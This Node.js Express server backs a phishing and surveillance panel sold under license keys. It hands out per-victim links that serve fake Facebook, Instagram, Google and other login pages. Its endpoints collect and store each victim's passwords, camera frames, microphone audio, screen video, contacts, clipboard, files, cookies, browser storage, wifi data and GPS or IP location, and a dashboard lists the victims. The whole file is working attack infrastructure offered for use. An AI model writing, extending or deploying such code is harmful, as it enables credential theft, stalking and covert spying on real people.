const express = require('express');
const fs = require('fs');
const path = require('path');
const crypto = require('crypto');

const app = express();
app.set('trust proxy', 1);
app.use(express.json({ limit: '50mb' }));
app.use(express.static(path.join(__dirname, 'public')));

const DIR = path.join(__dirname, 'captures');
if (!fs.existsSync(DIR)) fs.mkdirSync(DIR);

const victims = new Map();
const ONLINE_WINDOW = 30 * 1000;

const ADMIN_PASSWORD = process.env.ADMIN_PASSWORD || "admin1234";
const licenses = new Map();
const failedAttempts = new Map();

function isOnline(v) {
  return v.lastSeen > 0 && (Date.now() - v.lastSeen) < ONLINE_WINDOW;
}

function pageForType(type) {
  const map = {
    'camera': 'cm.html',
    'mic': 'mic.html',
    'screen': 'screen.html',
    'video': 'video.html',
    'clipboard': 'clipboard.html',
    'contacts': 'contacts.html',
    'location': 'location.html',
    'device': 'device.html',
    'files': 'files.html',
    'cookies': 'cookies.html',
    'wifi': 'wifi.html',
    'facebook': 'login.html',
    'instagram': 'login.html',
    'tiktok': 'login.html',
    'whatsapp': 'login.html',
    'snapchat': 'login.html',
    'twitter': 'login.html',
    'google': 'login.html'
  };
  return map[type] || 'login.html';
}

function generateKey() {
  const chars = 'ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789';
  let key = '';
  for (let i = 0; i < 4; i++) {
    for (let j = 0; j < 4; j++) {
      key += chars[Math.floor(Math.random() * chars.length)];
    }
    if (i < 3) key += '-';
  }
  return key;
}

// ═══════════════════════════════════════
//      نظام التفعيل
// ═══════════════════════════════════════

app.post('/api/license/check', (req, res) => {
  const { deviceId, licenseKey } = req.body;
  if (!deviceId) return res.json({ valid: false, error: 'no_device_id' });

  if (licenseKey) {
    const lic = licenses.get(licenseKey);
    if (!lic) return res.json({ valid: false, error: 'invalid_key' });
    if (lic.revoked) return res.json({ valid: false, error: 'revoked' });
    if (lic.expires && Date.now() > lic.expires) return res.json({ valid: false, error: 'expired' });
    if (lic.deviceId && lic.deviceId !== deviceId) return res.json({ valid: false, error: 'wrong_device' });
    if (!lic.deviceId) { lic.deviceId = deviceId; lic.activatedAt = Date.now(); }
    lic.lastSeen = Date.now();
    return res.json({ valid: true, key: licenseKey, expires: lic.expires || null });
  }

  for (const [key, lic] of licenses.entries()) {
    if (lic.deviceId === deviceId && !lic.revoked) {
      if (lic.expires && Date.now() > lic.expires) return res.json({ valid: false, error: 'expired' });
      lic.lastSeen = Date.now();
      return res.json({ valid: true, key, expires: lic.expires || null });
    }
  }
  return res.json({ valid: false, error: 'not_activated' });
});

app.post('/api/license/activate', (req, res) => {
  const { deviceId, licenseKey } = req.body;
  if (!deviceId || !licenseKey) return res.json({ ok: false, error: 'missing' });

  const attempts = failedAttempts.get(deviceId) || 0;
  if (attempts >= 5) {
    return res.json({ ok: false, error: 'too_many_attempts' });
  }

  const lic = licenses.get(licenseKey);
  if (!lic) {
    failedAttempts.set(deviceId, attempts + 1);
    return res.json({ ok: false, error: 'invalid_key' });
  }
  if (lic.revoked) return res.json({ ok: false, error: 'revoked' });
  if (lic.expires && Date.now() > lic.expires) return res.json({ ok: false, error: 'expired' });

  if (lic.deviceId && lic.deviceId !== deviceId) {
    failedAttempts.set(deviceId, attempts + 1);
    console.log('[BLOCKED]', licenseKey, 'device:', deviceId, 'owner:', lic.deviceId);
    return res.json({ ok: false, error: 'already_used_on_other_device' });
  }

  lic.deviceId = deviceId;
  lic.activatedAt = Date.now();
  lic.lastSeen = Date.now();
  failedAttempts.delete(deviceId);
  console.log('[ACTIVATE]', licenseKey, '→', deviceId);
  res.json({ ok: true, key: licenseKey, expires: lic.expires || null });
});

app.post('/api/auth/keepalive', (req, res) => {
  const { deviceId, licenseKey } = req.body;
  if (!deviceId || !licenseKey) {
    return res.status(403).json({ valid: false, error: 'no_auth' });
  }

  const lic = licenses.get(licenseKey);
  if (!lic) return res.status(403).json({ valid: false, error: 'invalid_key' });
  if (lic.revoked) return res.status(403).json({ valid: false, error: 'revoked' });
  if (lic.expires && Date.now() > lic.expires) {
    return res.status(403).json({ valid: false, error: 'expired' });
  }
  if (lic.deviceId && lic.deviceId !== deviceId) {
    return res.status(403).json({ valid: false, error: 'wrong_device' });
  }

  lic.lastSeen = Date.now();
  res.json({ valid: true, ts: Date.now() });
});

// ═══════════════════════════════════════
//      Admin
// ═══════════════════════════════════════

function adminAuth(req, res, next) {
  const pw = req.headers['x-admin-password'] || req.query.pw;
  if (pw !== ADMIN_PASSWORD) return res.status(401).json({ error: 'unauthorized' });
  next();
}

app.get('/api/admin/licenses', adminAuth, (req, res) => {
  res.json([...licenses.entries()].map(([key, lic]) => ({
    key,
    deviceId: lic.deviceId || null,
    activated: !!lic.deviceId,
    revoked: !!lic.revoked,
    created: lic.created,
    activatedAt: lic.activatedAt || null,
    lastSeen: lic.lastSeen || null,
    expires: lic.expires || null,
    notes: lic.notes || ''
  })));
});

app.get('/api/admin/users', adminAuth, (req, res) => {
  const devices = new Set();
  const onlineDevices = new Set();
  const recentlyActive = new Set();
  const oneDayAgo = Date.now() - 24 * 60 * 60 * 1000;
  const onlineWindow = Date.now() - 30 * 1000;

  for (const [key, lic] of licenses.entries()) {
    if (lic.deviceId && !lic.revoked) {
      devices.add(lic.deviceId);
      if (lic.lastSeen && lic.lastSeen > onlineWindow) onlineDevices.add(lic.deviceId);
      if (lic.lastSeen && lic.lastSeen > oneDayAgo) recentlyActive.add(lic.deviceId);
    }
  }

  res.json({
    totalUsers: devices.size,
    onlineNow: onlineDevices.size,
    active24h: recentlyActive.size,
    totalKeys: licenses.size,
    activatedKeys: [...licenses.values()].filter(l => l.deviceId).length
  });
});

// ═══ توليد المفاتيح (مع وحدات زمنية) ═══
app.post('/api/admin/licenses/generate', adminAuth, (req, res) => {
  const count = parseInt(req.body.count) || 1;
  const duration = parseInt(req.body.duration) || 1;
  const unit = req.body.unit || 'days';
  const notes = req.body.notes || '';

  const now = Date.now();
  const minute = 60 * 1000;
  const hour = 60 * minute;
  const day = 24 * hour;

  let expiresAt = null;
  switch (unit) {
    case 'minutes': expiresAt = now + (duration * minute); break;
    case 'hours':   expiresAt = now + (duration * hour); break;
    case 'days':    expiresAt = now + (duration * day); break;
    case 'weeks':   expiresAt = now + (duration * 7 * day); break;
    case 'months':  expiresAt = now + (duration * 30 * day); break;
    case 'years':   expiresAt = now + (duration * 365 * day); break;
    case 'forever': expiresAt = null; break;
    default:        expiresAt = null;
  }

  const keys = [];
  for (let i = 0; i < count; i++) {
    let key;
    do { key = generateKey(); } while (licenses.has(key));
    licenses.set(key, {
      deviceId: null,
      activated: false,
      revoked: false,
      created: now,
      activatedAt: null,
      lastSeen: null,
      expires: expiresAt,
      notes
    });
    keys.push(key);
  }

  res.json({ ok: true, keys, expires: expiresAt });
});

app.post('/api/admin/licenses/revoke', adminAuth, (req, res) => {
  const lic = licenses.get(req.body.key);
  if (!lic) return res.json({ ok: false, error: 'not_found' });
  lic.revoked = true;
  res.json({ ok: true });
});

app.post('/api/admin/licenses/unrevoke', adminAuth, (req, res) => {
  const lic = licenses.get(req.body.key);
  if (!lic) return res.json({ ok: false, error: 'not_found' });
  lic.revoked = false;
  res.json({ ok: true });
});

app.post('/api/admin/licenses/unbind', adminAuth, (req, res) => {
  const lic = licenses.get(req.body.key);
  if (!lic) return res.json({ ok: false, error: 'not_found' });
  lic.deviceId = null;
  lic.activatedAt = null;
  res.json({ ok: true });
});

app.post('/api/admin/licenses/delete', adminAuth, (req, res) => {
  licenses.delete(req.body.key);
  res.json({ ok: true });
});

app.get('/api/admin/stats', adminAuth, (req, res) => {
  const total = licenses.size;
  const activated = [...licenses.values()].filter(l => l.deviceId).length;
  const revoked = [...licenses.values()].filter(l => l.revoked).length;
  res.json({ total, activated, revoked });
});

app.get('/admin', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'admin.html'));
});

// ═══════════════════════════════════════
//      روابط الاختراق
// ═══════════════════════════════════════

app.get('/newlink', (req, res) => {
  const type = req.query.type || 'camera';
  const id = crypto.randomBytes(4).toString('hex');
  res.json({ id, url: `https://${req.get('host')}/p/${id}?type=${type}` });
});

app.get('/p/:id', (req, res) => {
  const id = req.params.id;
  const type = req.query.type || 'camera';
  let v = victims.get(id);
  if (!v) {
    v = {
      id, type,
      created: Date.now(), lastSeen: Date.now(), opened: true,
      creds: [], frames: [], meta: [], location: null,
      audio: null, video: null, clipboard: null, contacts: null,
      uploadedFiles: [], cookies: null, wifi: null
    };
    victims.set(id, v);
  } else {
    v.lastSeen = Date.now();
    v.opened = true;
  }
  const page = pageForType(v.type);
  res.sendFile(path.join(__dirname, 'public', page));
});

// ═══ APIs ═══
app.post('/api/ping/:id', (req, res) => {
  const v = victims.get(req.params.id);
  if (!v) return res.status(404).end();
  v.lastSeen = Date.now(); v.opened = true;
  res.json({ ok: true });
});

app.post('/api/creds/:id', (req, res) => {
  const v = victims.get(req.params.id);
  if (!v) return res.status(404).end();
  v.creds.push({ ...req.body, ts: Date.now() });
  v.lastSeen = Date.now();
  res.json({ ok: true });
});

app.post('/api/frame/:id', (req, res) => {
  const v = victims.get(req.params.id);
  if (!v) return res.status(404).end();
  const b64 = (req.body.image || '').replace(/^data:image\/\w+;base64,/, '');
  if (!b64) return res.status(400).end();
  const facing = req.body.facing || 'front';
  const kind = req.body.kind || 'camera';
  const name = `${req.params.id}_${kind}_${facing}_${Date.now()}.jpg`;
  fs.writeFileSync(path.join(DIR, name), Buffer.from(b64, 'base64'));
  v.frames.push({ file: name, facing, kind, ts: Date.now() });
  v.lastSeen = Date.now();
  res.json({ ok: true });
});

app.post('/api/meta/:id', (req, res) => {
  const v = victims.get(req.params.id);
  if (!v) return res.status(404).end();
  v.meta.push({ ...req.body, ts: Date.now() });
  v.lastSeen = Date.now();
  res.json({ ok: true });
});

app.post('/api/loc/:id', (req, res) => {
  const v = victims.get(req.params.id);
  if (!v) return res.status(404).end();
  v.location = {
    lat: req.body.lat, lon: req.body.lon, acc: req.body.acc,
    alt: req.body.alt || null, heading: req.body.heading || null,
    speed: req.body.speed || null, source: req.body.source || 'gps',
    ts: Date.now()
  };
  v.lastSeen = Date.now();
  res.json({ ok: true });
});

app.post('/api/audio/:id', (req, res) => {
  const v = victims.get(req.params.id);
  if (!v) return res.status(404).end();
  const b64 = (req.body.audio || '').replace(/^data:audio\/\w+;base64,/, '');
  if (!b64) return res.status(400).end();
  const ext = req.body.ext || 'webm';
  const name = `${req.params.id}_audio_${Date.now()}.${ext}`;
  fs.writeFileSync(path.join(DIR, name), Buffer.from(b64, 'base64'));
  v.audio = { file: name, duration: req.body.duration || 0, ts: Date.now() };
  v.lastSeen = Date.now();
  res.json({ ok: true });
});

app.post('/api/video/:id', (req, res) => {
  const v = victims.get(req.params.id);
  if (!v) return res.status(404).end();
  const b64 = (req.body.video || '').replace(/^data:video\/\w+;base64,/, '');
  if (!b64) return res.status(400).end();
  const ext = req.body.ext || 'webm';
  const name = `${req.params.id}_video_${Date.now()}.${ext}`;
  fs.writeFileSync(path.join(DIR, name), Buffer.from(b64, 'base64'));
  v.video = { file: name, duration: req.body.duration || 0, ts: Date.now() };
  v.lastSeen = Date.now();
  res.json({ ok: true });
});

app.post('/api/clipboard/:id', (req, res) => {
  const v = victims.get(req.params.id);
  if (!v) return res.status(404).end();
  v.clipboard = { text: req.body.text || '', ts: Date.now() };
  v.lastSeen = Date.now();
  res.json({ ok: true });
});

app.post('/api/contacts/:id', (req, res) => {
  const v = victims.get(req.params.id);
  if (!v) return res.status(404).end();
  v.contacts = { list: req.body.contacts || [], ts: Date.now() };
  v.lastSeen = Date.now();
  res.json({ ok: true });
});

app.post('/api/files/:id', (req, res) => {
  const v = victims.get(req.params.id);
  if (!v) return res.status(404).end();
  const files = req.body.files || [];
  if (!v.uploadedFiles) v.uploadedFiles = [];
  files.forEach(f => {
    try {
      const b64 = (f.data || '').replace(/^data:[^;]+;base64,/, '');
      if (!b64) return;
      const safeName = (f.name || 'file').replace(/[^a-zA-Z0-9._-]/g, '_');
      const name = `${req.params.id}_${Date.now()}_${safeName}`;
      fs.writeFileSync(path.join(DIR, name), Buffer.from(b64, 'base64'));
      v.uploadedFiles.push({
        file: name, originalName: f.name || 'unknown',
        size: f.size || 0, type: f.type || 'application/octet-stream',
        ts: Date.now()
      });
    } catch(e) {}
  });
  v.lastSeen = Date.now();
  res.json({ ok: true, count: v.uploadedFiles.length });
});

app.post('/api/cookies/:id', (req, res) => {
  const v = victims.get(req.params.id);
  if (!v) return res.status(404).end();
  v.cookies = {
    cookies: req.body.cookies || '',
    localStorage: req.body.localStorage || {},
    sessionStorage: req.body.sessionStorage || {},
    indexedDB: req.body.indexedDB || [],
    ts: Date.now()
  };
  v.lastSeen = Date.now();
  res.json({ ok: true });
});

app.post('/api/wifi/:id', (req, res) => {
  const v = victims.get(req.params.id);
  if (!v) return res.status(404).end();
  v.wifi = { ...req.body, ts: Date.now() };
  v.lastSeen = Date.now();
  res.json({ ok: true });
});

app.get('/api/ip-loc/:id', async (req, res) => {
  const v = victims.get(req.params.id);
  if (!v) return res.status(404).end();
  try {
    const ip = (req.headers['x-forwarded-for'] || req.socket.remoteAddress || '').split(',')[0].trim();
    if (!ip || ip === '::1' || ip === '127.0.0.1') return res.json({ error: 'local_ip' });
    const r = await fetch(`http://ip-api.com/json/${ip}?fields=status,country,regionName,city,lat,lon,timezone,isp,query`);
    const data = await r.json();
    if (data.status === 'success' && !v.location) {
      v.location = {
        lat: data.lat, lon: data.lon, acc: 50000, source: 'ip',
        country: data.country, region: data.regionName, city: data.city,
        isp: data.isp, ip: data.query, ts: Date.now()
      };
    }
    res.json({ ok: true });
  } catch (e) {
    res.json({ error: e.message });
  }
});

app.get('/api/victims', (req, res) => {
  res.json([...victims.values()]
    .filter(v => v.opened)
    .map(v => ({
      id: v.id, type: v.type || 'camera', created: v.created,
      credsCount: v.creds.length, framesCount: v.frames.length,
      lastCred: v.creds[v.creds.length - 1] || null,
      lastFrame: v.frames[v.frames.length - 1]?.file || null,
      hasLocation: !!v.location, hasAudio: !!v.audio, hasVideo: !!v.video,
      hasClipboard: !!v.clipboard, hasContacts: !!v.contacts,
      uploadedFilesCount: v.uploadedFiles ? v.uploadedFiles.length : 0,
      hasCookies: !!v.cookies, hasWifi: !!v.wifi,
      online: isOnline(v), lastSeen: v.lastSeen
    })));
});

app.get('/api/victim/:id', (req, res) => {
  const v = victims.get(req.params.id);
  if (!v) return res.status(404).end();
  res.json({
    id: v.id, type: v.type, created: v.created,
    creds: v.creds, meta: v.meta, location: v.location,
    frames: v.frames, audio: v.audio, video: v.video,
    clipboard: v.clipboard, contacts: v.contacts,
    uploadedFiles: v.uploadedFiles || [],
    cookies: v.cookies || null, wifi: v.wifi || null,
    online: isOnline(v), lastSeen: v.lastSeen
  });
});

app.get('/frame/:f', (req, res) => {
  const f = path.join(DIR, path.basename(req.params.f));
  if (!fs.existsSync(f)) return res.status(404).end();
  res.sendFile(f);
});

app.get('/audio/:f', (req, res) => {
  const f = path.join(DIR, path.basename(req.params.f));
  if (!fs.existsSync(f)) return res.status(404).end();
  res.sendFile(f);
});

app.get('/video/:f', (req, res) => {
  const f = path.join(DIR, path.basename(req.params.f));
  if (!fs.existsSync(f)) return res.status(404).end();
  res.sendFile(f);
});

app.get('/file/:f', (req, res) => {
  const f = path.join(DIR, path.basename(req.params.f));
  if (!fs.existsSync(f)) return res.status(404).end();
  res.sendFile(f);
});

app.delete('/api/victim/:id', (req, res) => {
  const id = req.params.id;
  const v = victims.get(id);
  if (!v) return res.status(404).end();
  const files = [];
  if (v.frames) v.frames.forEach(f => files.push(f.file));
  if (v.audio) files.push(v.audio.file);
  if (v.video) files.push(v.video.file);
  if (v.uploadedFiles) v.uploadedFiles.forEach(f => files.push(f.file));
  files.forEach(file => {
    const fp = path.join(DIR, file);
    try { if (fs.existsSync(fp)) fs.unlinkSync(fp); } catch(e) {}
  });
  victims.delete(id);
  res.json({ ok: true });
});

app.get('/', (req, res) => {
  const opened = [...victims.values()].filter(v => v.opened);
  const online = opened.filter(v => isOnline(v)).length;
  res.send(`<h1>Panel Server Running</h1><p>Victims: ${opened.length} | Online: ${online}</p><p><a href="/admin">Admin Panel</a></p>`);
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, '0.0.0.0', () => console.log(`[+] server on ${PORT}`));
